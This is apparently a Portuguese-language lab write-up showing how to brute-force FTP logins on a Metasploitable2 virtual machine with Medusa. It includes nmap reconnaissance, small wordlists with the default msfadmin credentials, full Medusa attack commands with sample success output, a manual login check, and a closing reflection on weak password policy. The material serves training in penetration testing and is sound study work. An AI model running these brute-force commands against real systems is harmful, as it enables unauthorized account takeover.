# Força Bruta em FTP com Medusa

## Contexto

O Metasploitable2 expõe, por padrão, um servidor **vsftpd 2.3.4** na porta 21 — uma versão historicamente vulnerável (inclusive a uma backdoor conhecida, não explorada neste documento, que é focado em força bruta). Para este cenário, o objetivo foi simular um atacante que não conhece credenciais válidas e tenta descobri-las por tentativa e erro.

## Reconhecimento do serviço

```bash
nmap -sV -p21 192.168.56.20
```

Saída esperada (resumida):

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

## Preparando as wordlists

Para manter o laboratório rápido e didático, foram usadas wordlists **pequenas e propositalmente construídas**, com o usuário e a senha padrão do Metasploitable2 (`msfadmin` / `msfadmin`) inseridos no meio da lista — e não no topo — para que o teste não fosse trivial demais.

`wordlists/usuarios.txt`:
```
root
admin
msfadmin
ftpuser
test
```

`wordlists/senhas.txt`:
```
123456
password
toor
msfadmin
admin123
```

> Em um cenário real de pentest autorizado, essas listas seriam muito maiores (ex.: `rockyou.txt`), mas aqui o foco é entender o mecanismo do ataque, não a força bruta massiva.

## Executando o ataque com Medusa

A sintaxe básica do Medusa segue o padrão: `-h` (host), `-U` (lista de usuários), `-P` (lista de senhas) e `-M` (módulo do serviço).

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

Parâmetros adicionais úteis:

| Parâmetro | Função |
|---|---|
| `-t` | Número de hosts testados em paralelo |
| `-f` | Para o ataque assim que a primeira credencial válida for encontrada |
| `-v 6` | Nível de verbosidade alto, mostra cada tentativa |

Comando completo utilizado no laboratório:

```bash
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -f -v 6
```

## Resultado

O Medusa reporta cada combinação testada e, ao encontrar uma válida, exibe uma linha como:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.20 User: msfadmin Password: msfadmin [SUCCESS]
```

## Validando o acesso manualmente

Após o Medusa indicar a credencial válida, o passo seguinte foi confirmar manualmente que o acesso realmente funciona — importante para não confiar cegamente na saída de uma ferramenta automatizada:

```bash
ftp 192.168.56.20
# login: msfadmin
# password: msfadmin
```

Com o login confirmado, foi possível listar o conteúdo do servidor (`ls`), validando que a credencial encontrada tem acesso real ao serviço.

## Reflexão

Esse cenário simples ilustra um ponto central dos ataques de força bruta: eles são, essencialmente, um problema de **espaço de busca**. Quanto menor e mais previsível o conjunto de credenciais possíveis (senhas fracas, usuários padrão, sem bloqueio de tentativas), mais rápido um atacante — automatizado ou não — encontra uma combinação válida. A velocidade com que o Medusa encontrou a credencial aqui não é "poder da ferramenta", é reflexo direto de más práticas de configuração (senha igual ao usuário, sem política de senha, sem limite de tentativas).
